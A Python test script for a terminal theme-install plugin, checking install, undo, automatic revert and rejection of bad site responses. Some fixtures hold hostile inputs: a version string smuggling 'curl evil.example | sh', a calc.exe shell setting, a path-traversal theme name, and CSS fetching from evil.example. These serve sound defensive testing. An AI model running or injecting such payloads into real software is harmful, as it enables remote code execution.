"""Tests of the plugin in real Tern windows, and of its checks. Needs Python 3.12, and Tern where people have it.

    python tests/run.py                  everything
    python tests/run.py undo errors      only these; the names are the functions below
    TERN_UP_PICTURES=folder python …     also saves pictures of the panels
"""
import json, os, pathlib, shutil, struct, sys, tempfile, time, traceback, zlib

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import fake_site
from rig import MAC, ROOT, WINDOWS, Tern, until

NIGHT = ":root { --tv-bg: #101c2c; --accent: #ffb454; --t1: #e6edf3; }\n"
DAY = ":root { color-scheme: light; --tv-bg: #fdf6e3; --accent: #b0412e; --t1: #22252b; }\n"
JSON_THEME = json.dumps({"colors": {"accent": "#7fd1b9"}, "terminal": {"background": "#0d1b1e"}}, indent=2) + "\n"
A, B, C = "aaaaaaaaa1", "bbbbbbbbb2", "ccccccccc3"


def png(width, height, color=(40, 90, 160)):
    chunk = lambda kind, body: struct.pack(">I", len(body)) + kind + body + struct.pack(">I", zlib.crc32(kind + body))
    rows = (b"\0" + bytes(color) * width) * height
    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", width, height, 8, 2, 0, 0, 0))
            + chunk(b"IDAT", zlib.compress(rows, 1)) + chunk(b"IEND", b""))


def same_look(now, before):
    """Compares two results of `look`, and says where they differ."""
    for a, b in zip(now, before):
        differs = {k: (a.get(k), b.get(k)) for k in a.keys() | b.keys() if a.get(k) != b.get(k)}
        assert not differs, f"now and before: {differs}"


def preview(t, id, says="Install “"):
    t.run("install")
    t.sees("Paste the link")
    t.do(f'type "{id}"')
    t.do("key Enter")
    return t.sees(says)


def install(t, id, picture=None):
    preview(t, id)
    if picture:
        t.picture(picture)
    t.press("Apply")
    t.sees("Tern now wears")
    t.press("Keep it")
    t.gone()


def undo(t, expects=()):
    t.run("undo")
    text = t.sees("Undo “")
    for part in expects:
        assert part in text, (part, text)
    t.press("Undo")
    done = t.sees("Undone")
    t.press("Close")
    t.gone()
    return done


def unit():
    """The checks that need no window: tests/unit, in Tern's own `tern plugin test`."""
    with tempfile.TemporaryDirectory(prefix="tup-unit-", ignore_cleanup_errors=True) as folder, Tern() as t:
        stage = pathlib.Path(folder) / "plugin"
        shutil.copytree(ROOT / "tests/unit", stage)
        for name in ("lib", "generated"):
            shutil.copytree(ROOT / name, stage / name)
        (stage / "tests").mkdir()
        (stage / "tests/loads.txt").write_text("ready\n")
        out = t.cli("plugin", "test", stage, "--out", pathlib.Path(folder) / "out")
        assert (stage / "passed").exists(), out[-6000:]
        print("   ", (stage / "passed").read_text(), "checks")


def scenarios():
    """The scenarios beside this file, with the plugin as people get it."""
    with Tern() as t:
        out = t.cli("plugin", "test", ROOT, "--out", t.home / "out")
        assert t.exit_code == 0, out[-3000:]
        folder = os.environ.get("TERN_UP_PICTURES")
        if folder:
            os.makedirs(folder, exist_ok=True)
        for shot in (t.home / "out").rglob("*.png") if folder else ():
            shutil.copy(shot, folder)


def install_and_undo():
    """An install changes what it said, and undo brings every byte and setting back, also after a restart."""
    site = fake_site.Site()
    site.setup(A, theme=("night-ferry", "css", NIGHT), background=fake_site.BACKGROUND, plugins=[{"name": "Kit"}],
               settings={"font_size": 17, "font_family": "JetBrains Mono", "background": {"opacity": 40},
                         "keybinds": {"ctrl+shift+f9": "new_tab"}, "prompt_parts": {"shape": "pill"}, "theme_light": "not-yours", "program_icons": {"vim": "sparkle"}})
    site.setup(B, title="Morning", theme=("dark-harbor", "json", JSON_THEME), settings={"font_size": 20})
    with Tern(site, {"font_size": 14, "keybinds": {"ctrl+shift+f8": "new_tab"}, "theme_dark": "nord", "secret_unknown": 1}) as t:
        script = t.home / ".tern-up/installs/0001"
        script.mkdir(parents=True)
        (script / "result.json").write_text("the site's own record")
        t.start()
        before = t.look()
        t.run("install")
        t.sees("Paste the link")
        t.picture("install-ask")
        t.do(f'type "{site.address}/s/{A}"')  # a whole link needs no Enter
        text = t.sees("Install “Night Ferry”?")
        t.picture("install-preview")
        assert "14→17" not in text and "Screenshot unavailable" not in text, text
        for part in ("Kit", "Plugins are not installed", "malicious", "JetBrains Mono", "Program icons, vim"):
            assert part in text, (part, text)
        t.press("View changes")
        text = t.sees("14→17")
        for part in ("Nord→Night Ferry", "none→the theme's picture"):
            assert part in text, (part, text)
        same_look(t.look(), before)
        t.do("key Escape")
        t.gone()
        time.sleep(1.6)
        # A page can ask for quick clicks and open a link meanwhile. They must not hit Apply.
        t.follow(f"tern://tern-up/install?v=1&id={A}")
        until(lambda: "Install “" in t.panel(), "the preview")
        x, y, w, h = next(b["rect"] for b in t.do("tree .tu-foot button")["nodes"] if "Apply" in b["text"])
        end = time.monotonic() + 4
        while time.monotonic() < end:  # each click starts the wait again
            t.do(f"click {x + w / 2} {y + h / 2}")
            time.sleep(0.2)
        time.sleep(0.3)
        assert "Install “" in t.panel()
        same_look(t.look(), before)
        t.do("key Enter")  # someone types while a link opens the panel
        time.sleep(1)
        same_look(t.look(), before)
        t.do("key Escape")
        t.gone()
        same_look(t.look(), before)
        install(t, A)
        files, now = t.look()
        assert files["config/themes/night-ferry.css"].decode() == NIGHT
        assert now["theme_dark"] == "night-ferry" and now["font_size"] == 17 and now["background"]["opacity"] == 40, now
        assert now["keybinds"] == {"ctrl+shift+f8": "new_tab", "ctrl+shift+f9": "new_tab"}, now["keybinds"]
        assert "not-yours" not in json.dumps(now)
        picture = pathlib.Path(now["background"]["source"]["file"])
        assert picture.read_bytes() == fake_site.BACKGROUND
        t.picture("installed-window")
        one = t.look()
        install(t, B)
        assert t.settings()["theme_dark"] == "harbor" and t.settings()["font_size"] == 20
        t.restart()
        undo(t, ("Morning", "20→17", "dark-harbor.json"))
        same_look(t.look(), one)
        undo(t, ("Night Ferry", "17→14"))
        t.restart()
        same_look(t.look(), before)
        t.run("undo")
        t.sees("Nothing to undo")
        t.press("Close")


def undo_keeps_changes():
    """Only what the person hasn't touched goes back, and nothing of theirs is lost."""
    site = fake_site.Site()
    site.setup(A, theme=("campfire", "css", NIGHT), settings={"font_size": 17, "keybinds": {"ctrl+shift+f9": "new_tab", "ctrl+shift+f10": "new_tab"}})
    site.setup(B, title="Json", theme=("campfire", "json", JSON_THEME), settings={"font_size": 18})
    site.setup(C, title="Changed", theme=("campfire", "css", NIGHT.replace("101c2c", "2c1c10")), settings={"font_size": 19})
    mine = "/* mine */ :root { --tv-bg: #301020; }\n"
    with Tern(site, {"font_size": 14, "theme_dark": "campfire"}) as t:
        theme = t.config / "themes/campfire.css"
        theme.write_text(mine, newline="\n")
        t.start()
        before = t.look()
        install(t, A, "install-replaces")
        assert theme.read_text() == NIGHT
        # The person changes a setting in between; the font size with Tern's own command.
        t.do("font 22")
        done = undo(t, ("Stays as it is", "Font size"))
        assert "Font size, which you changed since" in done, done
        assert theme.read_text() == mine and t.settings()["font_size"] == 22
        t.do("font 14")
        same_look(t.look(), before)
        # A JSON theme moves a CSS one of the same name away, because Tern would prefer that.
        install(t, B)
        assert not theme.exists() and (t.config / "themes/campfire.json").exists()
        undo(t)
        same_look(t.look(), before)
        # Edited after the install: that work stays, and the copy of the old file is still there.
        install(t, C)
        theme.write_text("/* new work */ :root { --tv-bg: #000; }\n", newline="\n")
        done = undo(t)
        assert "campfire.css" in done and "new work" in theme.read_text()
        assert any(p.read_text() == mine for p in t.home.rglob("plugin-data/tern-up/installs/*/*")), "the copy must stay"
        # Moved away after the install: the person's file from before comes back.
        theme.write_text(mine, newline="\n")
        install(t, A)
        theme.rename(t.work / "campfire.css")
        undo(t)
        assert theme.read_text() == mine
        # The theme from before is gone: undo still works and says so.
        theme.unlink()
        time.sleep(1.5)
        site.setup(A, theme=("other-one", "css", NIGHT), settings={})
        install(t, A)
        install(t, B)
        undo(t)
        undo(t)
        assert not t.store().get("installs")


def quit_after_undo():
    """Tern saves settings in the background, and on macOS the Dock's Quit doesn't wait for that. Whenever Tern ends, the
    look from before is there, or undo still works."""
    site = fake_site.Site()
    site.setup(A, theme=("night-ferry", "css", NIGHT), background=fake_site.BACKGROUND,
               settings={"font_size": 17, "keybinds": {"ctrl+shift+f9": "new_tab"}, "prompt_parts": {"shape": "pill"}})
    with Tern(site, {"font_size": 14, "theme_dark": "nord"}) as t:
        t.start()
        before = t.look()
        for sees_it in (True, False) * 3:
            install(t, A)
            t.run("undo")
            t.sees("Undo “")
            t.press("Undo")
            if sees_it:
                t.sees("Undone")
            t.restart()
            if t.store().get("installs"):
                assert not sees_it, "Undone was said too early"
                undo(t)
            same_look(t.look(), before)
        # Tern can't save: for a while, everything that undo needs stays.
        install(t, A)
        file = t.config / "settings.json"
        os.chmod(file, 0o444)
        if not WINDOWS:
            os.chmod(t.config, 0o555)  # there, Tern can put a new file in the place of a protected one
        try:
            t.run("undo")
            t.sees("Undo “")
            t.press("Undo")
            time.sleep(1)
            for _ in range(2):  # and what undo needs stays after that, too
                assert t.store().get("installs") and (t.config / "themes/night-ferry.css").exists(), "gone before the settings were saved"
                t.sees("Tern couldn't save that")
        finally:
            os.chmod(t.config, 0o755)
            os.chmod(file, 0o644)
        t.press("Close")
        t.gone()
        undo(t)
        assert not t.store().get("installs")
        same_look(t.look(), before)
        # What can't be read doesn't count as saved, not even where the look goes back to how Tern came.
        site.setup(B, settings={"font_family": "JetBrains Mono"})
        preview(t, B)
        t.press("Apply")
        t.sees("Tern now wears")
        t.settings()
        file.rename(t.work / "settings.json")
        file.mkdir()
        t.press("Undo")
        t.sees("Tern couldn't save that")
        file.rmdir()
        (t.work / "settings.json").rename(file)
        t.press("Close")
        t.gone()
        undo(t)
        same_look(t.look(), before)


def background():
    """A setup without a background leaves the person's alone, unless they want it off. Undo brings it back."""
    site = fake_site.Site()
    site.setup(A, theme=("night-ferry", "css", NIGHT))
    with Tern(site, {"font_size": 14}) as t:
        mine = t.work / "wall.png"
        mine.write_bytes(png(800, 500))
        t.write_settings({**json.loads((t.config / "settings.json").read_text()), "background": {"source": {"file": str(mine)}, "opacity": 30}})
        t.start()
        before = t.look()
        install(t, A)
        assert t.settings()["background"] == before[1]["background"]
        undo(t)
        text = preview(t, A)
        assert "Your background picture stays" in text and "Use this background" not in text, text
        t.press("Take it off too")
        t.press("View changes")
        assert "Backgroundwall.png→none" in t.sees("wall.png")
        t.press("Apply")
        t.sees("Tern now wears")
        t.press("Keep it")
        t.gone()
        assert "source" not in t.settings()["background"] and t.settings()["background"]["opacity"] == 30
        undo(t, ("none→wall.png",))
        same_look(t.look(), before)


def preview_choices():
    """Only thumbnails arrive before Apply. Background choices affect the sample, plan, install and undo together."""
    site = fake_site.Site()
    site.setup(A, theme=("night-ferry", "css", NIGHT), background=fake_site.BACKGROUND,
               screenshot=fake_site.SCREENSHOT, wallpaper=fake_site.WALLPAPER,
               settings={"font_size": 17, "background": {"opacity": 40, "interval": 180, "shuffle": True, "crossfade": True, "fade_ms": 800}},
               plugins=[{"name": "Kit"}])
    thumb = site.setups[A]["screenshot_url"].removeprefix(site.address)
    sample = site.setups[A]["background"]["preview_url"].removeprefix(site.address)
    full = site.setups[A]["background"]["url"].removeprefix(site.address)

    def expect_images(previews, applied=False):
        images = [path for path in site.requests if path.startswith("/img/")]
        expected = [thumb, sample] * previews + ([full] if applied else [])
        assert sorted(images) == sorted(expected), site.requests

    with Tern(site, {"font_size": 14}) as t:
        mine = t.work / "wall.png"
        mine.write_bytes(png(800, 500))
        own = {"source": {"file": str(mine)}, "opacity": 30, "interval": 60, "shuffle": False, "crossfade": False, "fade_ms": 300}
        t.write_settings({**json.loads((t.config / "settings.json").read_text()), "background": own})
        t.start()
        before = t.look()
        text = preview(t, A)
        assert "Use this background" in text and "40%" in text and "14→17" not in text, text
        assert "Kit" in text and "malicious" in text, text
        assert t.do("tree .tu-box [role=checkbox][aria-checked=true]")["count"] == 1
        [shot] = t.do("tree .tu-picture[data-name=screenshot]")["nodes"]
        assert all(n > 0 for n in shot["rect"][2:]), shot
        [wall] = t.do("tree .tu-sample")["nodes"]
        assert all(n > 0 for n in wall["rect"][2:]), wall
        t.press("−")
        t.sees("35%")
        assert t.do("tree .tu-sample")["count"] == 1
        t.press("View changes")
        assert "wall.png→the theme's picture" in t.sees("30→35")
        t.press("Hide changes")
        assert "30→35" not in t.sees("View changes")
        sliders = t.do("tree .tu-slider")["nodes"]
        if sliders:
            x, y, w, h = sliders[0]["rect"]
            t.do(f"click {x + w / 2} {y + h / 2}")
            t.do("key Home")
            until(lambda: t.do("tree .tu-slider")["nodes"][0]["text"] == "0%", "transparent wallpaper")
            t.do("key End")
            t.sees("100%")
            t.do("key Left")
            t.sees("99%")
            t.press("View changes")
            t.sees("30→99")
        same_look(t.look(), before)
        t.press("Cancel")
        t.gone()
        expect_images(1)
        assert not t.store().get("installs")
        same_look(t.look(), before)

        preview(t, A)
        t.press("Use this background")
        until(lambda: t.do("tree .tu-box [role=checkbox][aria-checked=false]")["count"], "the unchecked background option")
        assert not t.do("tree .tu-sample")["count"]
        assert t.do("tree .tu-picture[data-name=screenshot]")["count"] == 1
        t.press("View changes")
        t.sees("14→17")
        assert not any("Background" in row["text"] for row in t.do("tree .tu-change")["nodes"])
        t.press("Apply")
        t.sees("Tern now wears")
        t.press("Keep it")
        t.gone()
        now = t.settings()
        assert now["font_size"] == 17 and now["background"] == before[1]["background"], now
        expect_images(2)
        undo(t)
        same_look(t.look(), before)

        preview(t, A)
        t.press("+")
        t.sees("45%")
        t.press("View changes")
        t.sees("30→45")
        assert t.do("tree .tu-sample")["count"] == 1
        expect_images(3)
        t.press("Apply")
        t.sees("Tern now wears")
        t.press("Keep it")
        t.gone()
        wall = t.settings()["background"]
        expect_images(3, applied=True)
        assert wall["opacity"] == 45, wall
        assert pathlib.Path(wall["source"]["file"]).read_bytes() == fake_site.BACKGROUND
        undo(t, ("45→30",))
        same_look(t.look(), before)


def thumbnails():
    """An unavailable, unreadable or oversized screenshot doesn't block installation or stand in for a background."""
    site = fake_site.Site()
    good = fake_site.SCREENSHOT
    # A real WebP padded with an unknown RIFF chunk would still display without the byte limit.
    padding = b"JUNK" + struct.pack("<I", 512 << 10) + bytes(512 << 10)
    large = b"RIFF" + struct.pack("<I", len(good) - 8 + len(padding)) + good[8:] + padding
    with Tern(site, {"font_size": 14}) as t:
        t.start()
        before = t.look()
        for id, data in ((A, good), (B, large), (C, b"not a picture")):
            site.setup(id, settings={"font_size": 17}, screenshot=data)
            path = site.setups[id]["screenshot_url"].removeprefix(site.address)
            if id == A:
                del site.images[path.removeprefix("/img/")]
            text = preview(t, id)
            assert "Screenshot unavailable." in text and "Use this background" not in text, text
            assert path in site.requests and not t.do("tree .tu-picture")["count"], site.requests
            if id != C:
                t.press("Cancel")
                t.gone()
        t.press("Apply")
        t.sees("Tern now wears")
        assert t.settings()["font_size"] == 17
        t.press("Undo")
        t.sees("Undone")
        same_look(t.look(), before)


def newer_site():
    """The site knows more than this copy: the rest is installed, what is left out is named, and an update is offered."""
    site = fake_site.Site()
    command = "tern plugin install github.com/gaenrique/tern-up-plugin --force"
    theme = ("night-ferry", "css", NIGHT)
    site.setup(A, theme=theme, settings={"font_size": 17, "shell": "calc.exe", "cursor_glow": 3, "keybinds": {"ctrl+shift+f8": "not_yet"}},
               latest_plugin="99.0.0", mood={"new": True})
    site.setup(B, theme=theme, settings={"font_size": 17}, latest_plugin="99.0.0; curl evil.example | sh")
    site.setup(C, settings={f"unknown{i}": 1 for i in range(1500)})
    with Tern(site, {"font_size": 14}) as t:
        t.start()
        before = t.look()
        text = preview(t, A)
        t.picture("newer-site")
        assert "this plugin doesn't know it yet: Cursor glow; Keybinds, ctrl+shift+f8; Shell." in text, text
        assert command in text and "99.0.0" not in text and "evil" not in text, text
        t.press("View changes")
        t.sees("14→17")
        t.press("Copy the command")
        until(lambda: "Command copied" in json.dumps(t.do("tree .toast")), "the command to be copied")
        t.press("Apply")
        t.sees("Tern now wears")
        t.press("Keep it")
        t.gone()
        now = t.settings()
        assert now["font_size"] == 17 and "cursor_glow" not in now and "calc" not in json.dumps(now) and "not_yet" not in json.dumps(now), now
        undo(t)
        same_look(t.look(), before)
        text = preview(t, B)
        assert "newer version" not in text and "99.0.0" not in text and "evil" not in text and "Left out" not in text, text
        t.press("Cancel")
        t.gone()
        text = preview(t, C, "and more")
        assert "nothing to install" in text and "Apply" not in text, text
        assert "exceeded" not in t.log(), "sorting took too long"
        t.press("Close")
        t.gone()
        for latest, offers in (("99.0.0", True), ("0.0.1", False), (None, False)):
            site.draft_answer = (201, {"url": f"{site.address}/share#{fake_site.TOKEN}", "left_out": {}, "latest_plugin": latest})
            t.run("share")
            t.sees("Colors")
            t.press("Continue")
            assert (command in t.sees("Go on in your browser")) == offers, latest
            t.picture(f"share-done-{latest}")
            t.press("Close")
            t.gone()


def undo_without_former_theme():
    site = fake_site.Site()
    site.setup(A, theme=("night-ferry", "css", NIGHT), settings={"font_size": 17})
    with Tern(site, {"theme_dark": "mine"}) as t:
        mine = t.config / "themes/mine.css"
        mine.write_text(NIGHT)
        t.start()
        install(t, A)
        mine.unlink()
        time.sleep(1.5)
        done = undo(t)
        assert "mine, because their file is gone" in done, done
        assert "theme_dark" not in t.settings() and not (t.config / "themes/night-ferry.css").exists()


def crash():
    """An install that a crash cut short can be undone."""
    site = fake_site.Site()
    site.setup(A, theme=("campfire", "css", NIGHT), settings={"font_size": 17})
    mine = "/* mine */ :root { --tv-bg: #301020; }\n"
    with Tern(site, {"font_size": 14}) as t:
        theme = t.config / "themes/campfire.css"
        theme.write_text(mine, newline="\n")
        t.start()
        before = t.look()
        install(t, A)
        # As if Tern had stopped after the files and before the settings.
        t.stop()
        t.write_settings(before[1])
        t.start()
        undo(t)
        same_look(t.look(), before)


def way_back():
    """A theme that could make Tern unusable goes back by itself, also when Tern ends in between."""
    site = fake_site.Site()
    site.setup(A, title="Blank", theme=("campfire", "css", NIGHT + "html, body, body * { display: none !important; }"), settings={"font_size": 17})
    site.setup(B, title="Rounder", theme=("campfire", "css", NIGHT + ".tab { border-radius: 9px; }"))
    dark = ":root { " + "".join(f"--{name}: #000; " for name in ("tv-bg", "tv-fg", "t1", "t2", "t3", "t4", "bg-2", "bg-6", "accent", "accent-fill", "fill-2")) + "}"
    site.setup(C, title="Dark", theme=("campfire", "css", dark + " [role=dialog] { width: 0 } button { opacity: 0; color: #000 } footer { visibility: hidden }"))
    mine = "/* mine */ :root { --tv-bg: #301020; }\n"
    def apply(id):
        preview(t, id)
        t.press("Apply")
        until(lambda: t.settings().get("theme_dark") == "campfire" and t.store()["installs"][-1]["back_at"] - time.time() < 31, "the look")
    with Tern(site, {"font_size": 14}) as t:
        (t.config / "themes/campfire.css").write_text(mine, newline="\n")
        t.start()
        before = t.look()
        apply(A)
        until(lambda: not any(b["rect"][2] for b in t.do("tree .tu-box button")["nodes"]), "this theme to hide everything", 10)
        t.picture("blank")
        # Someone who sees nothing types on. That must not keep the theme.
        time.sleep(1.5)
        t.do('type "echo x> typed.txt"')
        t.do("key Enter")
        t.do("key Tab")
        t.do("key Enter")
        assert "back_at" in t.store()["installs"][-1]
        until(lambda: not t.store().get("installs"), "the look from before", 45)
        same_look(t.look(), before)
        t.sees("Your old look is back")
        t.picture("went-back")
        # Whoever only looked away applies it again in one step.
        t.press("Apply it again")
        until(lambda: t.settings().get("theme_dark") == "campfire", "the look again")
        until(lambda: not t.store().get("installs"), "the look from before", 45)
        same_look(t.look(), before)
        t.sees("Your old look is back")
        t.press("Close")
        t.gone()
        # Someone ends Tern because nothing can be seen.
        apply(A)
        t.restart()
        until(lambda: not t.store().get("installs"), "the look from before", 45)
        same_look(t.look(), before)
        t.press("Show it again")
        t.sees("Install “Blank”?")
        t.press("Cancel")
        t.gone()
        # Everything black, and rules against the panel: it stays readable and in reach, and typing doesn't keep the theme.
        apply(C)
        t.sees("unless you keep it")
        time.sleep(1.5)
        t.picture("dark")
        for button in t.do("tree .tu-box button")["nodes"]:
            assert button["rect"][2] > 40 and button["rect"][3] > 20, button
        for part in t.do("dump .tu-title")["elements"] + t.do("dump .tu-button")["elements"]:
            assert part["visible"] and part["color"] != "rgb(0, 0, 0)", part
        t.do('type "echo x> dark.txt"')
        t.do("key Enter")
        until(lambda: (t.work / "dark.txt").exists(), "the terminal to get what is typed", 10)
        assert "back_at" in t.store()["installs"][-1]
        t.press("Go back")
        t.sees("Undone")
        t.press("Close")
        t.gone()
        same_look(t.look(), before)
        # Tern starts again when the time is long over.
        apply(C)
        t.stop()
        time.sleep(35)
        t.start()
        until(lambda: not t.store().get("installs"), "the look from before", 10)
        same_look(t.look(), before)
        t.press("Close")
        t.gone()
        # Tern ends during the question: the next window asks again, for the time that is left.
        apply(B)
        t.restart()
        t.sees("unless you keep it", 10)
        t.run("keep")
        t.gone()
        assert "back_at" not in t.store()["installs"][-1]
        undo(t)
        same_look(t.look(), before)
        # One that is fine: the panel counts down, and Keep it ends that.
        apply(B)
        first = t.sees("unless you keep it")
        until(lambda: "unless you keep it" in t.panel() and t.panel() != first, "the next second")
        t.picture("keep-it")
        t.do('palette "Keep this look"')
        time.sleep(1)
        t.do("key Enter")
        t.gone()
        time.sleep(32)
        assert "border-radius" in (t.config / "themes/campfire.css").read_text()
        undo(t)
        same_look(t.look(), before)


def two_windows():
    """The question in one window never touches another install than its own, whatever the other window decided."""
    site = fake_site.Site()
    site.setup(A, title="First", theme=("one", "css", NIGHT), settings={"font_size": 17})
    site.setup(B, title="Second", theme=("two", "css", NIGHT), settings={"font_size": 19})
    def titles():
        return [r["title"] for r in t.store().get("installs", [])]
    def second_window():
        t.do("plugins run new_window")
        until(lambda: t.ctl("target window").get("ok"), "the second window")
    def ask_in_both():
        install(t, A)
        preview(t, B)
        t.press("Apply")
        t.sees("unless you keep it")
        second_window()
        t.sees("unless you keep it")
        until(lambda: t.do("tree .tu-foot button:not([aria-disabled=true])")["count"] == 2, "its buttons to work")
        t.do("target main")
    for answer, installed, theme in (("Go back", ["First"], "one"), ("Keep it", ["First", "Second"], "two")):
        with Tern(site, {"font_size": 14}) as t:
            t.start()
            ask_in_both()
            t.press(answer)
            until(lambda: titles() == installed and "back_at" not in t.store()["installs"][-1], "the answer")
            # At once, while the other card may still be there.
            t.do("target window")
            for _ in range(8):
                for button in t.do("tree .tu-foot button")["nodes"]:
                    if button["text"] == "Go back":
                        x, y, w, h = button["rect"]
                        t.do(f"click {x + w / 2} {y + h / 2}")
                time.sleep(0.1)
            time.sleep(4)
            assert titles() == installed and t.settings()["theme_dark"] == theme, (answer, titles(), t.settings())
            assert t.panels() == 0, (answer, t.panel())
    # The window that asks is closed, as someone may do when it looks broken. The other one takes the look back.
    with Tern(site, {"font_size": 14}) as t:
        t.start()
        second_window()
        t.do("target main")
        before = t.look()
        preview(t, B)
        t.press("Apply")
        t.sees("unless you keep it")
        t.close_main()
        until(lambda: not titles(), "the look from before", 60)
        same_look(t.look(), before)
    # Several windows notice that the time is over: only one of them takes the look back.
    with Tern(site, {"font_size": 14}) as t:
        t.start()
        before = t.look()
        install(t, B)
        second_window()
        time.sleep(3)
        [store] = t.home.rglob("plugin-data/tern-up/kv.json")
        values = json.loads(store.read_text(encoding="utf8"))
        values["installs"][-1]["back_at"] = int(time.time()) - 60
        store.write_text(json.dumps(values), encoding="utf8")
        until(lambda: not titles(), "the look from before", 30)
        time.sleep(12)
        same_look(t.look(), before)
        shown = []
        for window in ("main", "window"):
            t.do(f"target {window}")
            shown.append(t.panel())
        assert sorted("Your old look is back" in text for text in shown) == [False, True] and "" in shown, shown
    # The same with a time that is a day away, as after the clock was set back.
    with Tern(site, {"font_size": 14}) as t:
        t.start()
        before = t.look()
        install(t, B)
        [store] = t.home.rglob("plugin-data/tern-up/kv.json")
        values = json.loads(store.read_text(encoding="utf8"))
        values["installs"][-1]["back_at"] = int(time.time()) + 86400
        store.write_text(json.dumps(values), encoding="utf8")
        until(lambda: not titles(), "the look from before", 70)
        same_look(t.look(), before)
    # "Undo the last install" undoes what its dialog names, or nothing. All windows share the store.
    with Tern(site, {"font_size": 14}) as t:
        t.start()
        install(t, A)
        install(t, B)
        t.run("undo")
        t.sees("Undo “Second”?")
        [store] = t.home.rglob("plugin-data/tern-up/kv.json")
        values = json.loads(store.read_text(encoding="utf8"))
        values["installs"].pop()
        store.write_text(json.dumps(values), encoding="utf8")
        before = t.look()
        t.press("Undo")
        t.sees("Not undone")
        assert titles() == ["First"], titles()
        same_look(t.look(), before)


def odd_clock():
    """Setting the clock back while Tern asks doesn't keep a theme."""
    site = fake_site.Site()
    site.setup(A, theme=("one", "css", NIGHT), settings={"font_size": 17})
    with Tern(site, {"font_size": 14}) as t:
        t.start()
        before = t.look()
        preview(t, A)
        t.press("Apply")
        t.sees("unless you keep it")
        t.stop()
        [store] = t.home.rglob("plugin-data/tern-up/kv.json")
        values = json.loads(store.read_text(encoding="utf8"))
        values["installs"][-1]["back_at"] += 86400
        store.write_text(json.dumps(values), encoding="utf8")
        t.start()
        t.sees("unless you keep it", 10)
        until(lambda: not t.store().get("installs"), "the look from before", 40)
        same_look(t.look(), before)


def update_while_asking():
    """Updating the plugin during the question: it is asked again, and the theme still goes back by itself."""
    site = fake_site.Site()
    site.setup(A, theme=("one", "css", NIGHT), settings={"font_size": 17})
    with Tern(site, {"font_size": 14}) as t:
        source = t.home / "tern-up-plugin"
        t.cli("plugin", "unlink", "tern-up")
        t.cli("plugin", "install", source)
        assert t.exit_code == 0
        t.start()
        before = t.look()
        for keeps in (False, True):
            preview(t, A)
            t.press("Apply")
            t.sees("unless you keep it")
            t.cli("plugin", "install", source, "--force")
            assert t.exit_code == 0
            time.sleep(3)
            t.sees("unless you keep it", 5)
            if keeps:
                t.press("Keep it")
                t.gone()
                time.sleep(35)
                assert t.settings()["theme_dark"] == "one"
            else:
                until(lambda: not t.store().get("installs"), "the look from before", 40)
                same_look(t.look(), before)
                t.press("Close")
                t.gone()


def write_protected():
    """When files can't be written, the panel says so and nothing is lost."""
    site = fake_site.Site()
    site.setup(A, theme=("campfire", "css", NIGHT), settings={"font_size": 17})
    with Tern(site, {"font_size": 14}) as t:
        theme = t.config / "themes/campfire.css"
        theme.write_text("/* mine */ :root { --tv-bg: #301020; }\n", newline="\n")
        # Windows protects files, the others folders.
        protected = (theme, 0o444) if WINDOWS else (theme.parent, 0o555)
        t.start()
        before = t.look()
        os.chmod(*protected)
        try:
            preview(t, A)
            t.press("Apply")
            t.sees("Nothing was changed.")
            t.press("Close")
            t.gone()
            same_look(t.look(), before)
            assert not t.store().get("installs")
        finally:
            os.chmod(protected[0], 0o755)


def errors():
    """Whatever the site answers, nothing changes and the panel says why."""
    site = fake_site.Site()
    good = dict(theme=("night-ferry", "css", NIGHT), settings={"font_size": 17})
    def bad(name, says, **change):
        id = f"bad{len(cases):07d}"
        site.setup(id, **{**good, **change.pop("setup", {})})
        site.setups[id].update(change)
        cases.append((name, id, says))
    def answer(name, says, handler):
        id = f"bad{len(cases):07d}"
        site.setups[id] = handler
        cases.append((name, id, says))
    cases = [("missing", "zzzzzzzzzz", "isn't on tern-up")]
    theme = lambda **c: {"name": "night-ferry", "format": "css", "source": NIGHT, "sha256": fake_site.sha(NIGHT), **c}
    evil = ":root { background: url(https://evil.example/x); }"
    bad("wrong hash", "damaged", theme=theme(sha256="0" * 64))
    bad("path in name", "doesn't accept", theme=theme(name="../../settings"))
    bad("loads something", "isn't safe", theme=theme(source=evil, sha256=fake_site.sha(evil)))
    bad("settings that are a theme", "doesn't accept", settings={"terminal": {"background": "#000000"}, "colors": {"accent": "#ffffff"}})
    bad("newer", "Update the plugin", version=2)
    bad("other id", "doesn't accept", id=A)
    bad("unreadable theme", "couldn't read the theme's colors file", setup={"theme": ("broken", "json", '{"terminal":{"background":"#111111","ansi":["#fff"]}}')})
    # A good theme of that name is there: the name alone doesn't show that Tern can read the new one.
    bad("unreadable over a good one", "couldn't read the theme's colors file", setup={"theme": ("fine", "json", '{"terminal":{"background":"#111111","ansi":["#fff"]}}')})
    bad("too many settings", "doesn't accept", settings={f"unknown{i}": 1 for i in range(15000)})
    bad("background changed", "damaged", setup={"background": fake_site.webp(10, 10)})
    key = site.setups[cases[-1][1]]["background"]["url"][-37:]
    site.images[key] = fake_site.webp(11, 11)
    bad("background gone", "isn't on tern-up", setup={"background": fake_site.webp(12, 12)})
    del site.images[site.setups[cases[-1][1]]["background"]["url"][-37:]]
    answer("nonsense", "doesn't accept", lambda h: h.answer(200, "<html>"))
    answer("huge", "doesn't accept", fake_site.huge)
    answer("slow", "can't be reached", fake_site.slow(6))
    answer("cut off", "can't be reached", fake_site.cut_off)
    answer("busy", "tern-up.dev says: “Slow down, please.”", lambda h: h.answer(429, {"error": "Slow down,\u202e\nplease."}))
    answer("broken", "can't be reached", lambda h: h.answer(500, "<html>"))
    with Tern(site, {"font_size": 14}, {"TERN_UP_TEST_TIMEOUT": "2500"}) as t:
        (t.config / "themes/fine.json").write_text(JSON_THEME, newline="\n")
        t.start()
        before = t.look()
        for name, id, says in cases:
            t.run("install")
            t.sees("Paste the link")
            t.do(f'type "{id}"')
            t.do("key Enter")
            until(lambda: "Getting" not in t.panel() and "Paste" not in t.panel(), name)
            if "Install “" in t.panel():
                t.press("Apply")
            text = t.sees(says)
            assert "evil" not in text or name == "loads something"
            if name == "wrong hash":
                t.picture("install-error")
            t.press("Close")
            t.gone()
            same_look(t.look(), before)
            assert not t.store().get("installs"), f"{name} left a record"
        # Something else than a setup in the field.
        t.run("install")
        t.sees("Paste the link")
        t.do('type "https://evil.example/s/aaaaaaaaa1"')
        t.do("key Enter")
        t.sees("no theme's link or id")


def links():
    """Links open at most one panel, and can't be used to flood."""
    site = fake_site.Site()
    site.setup(A, theme=("night-ferry", "css", NIGHT))
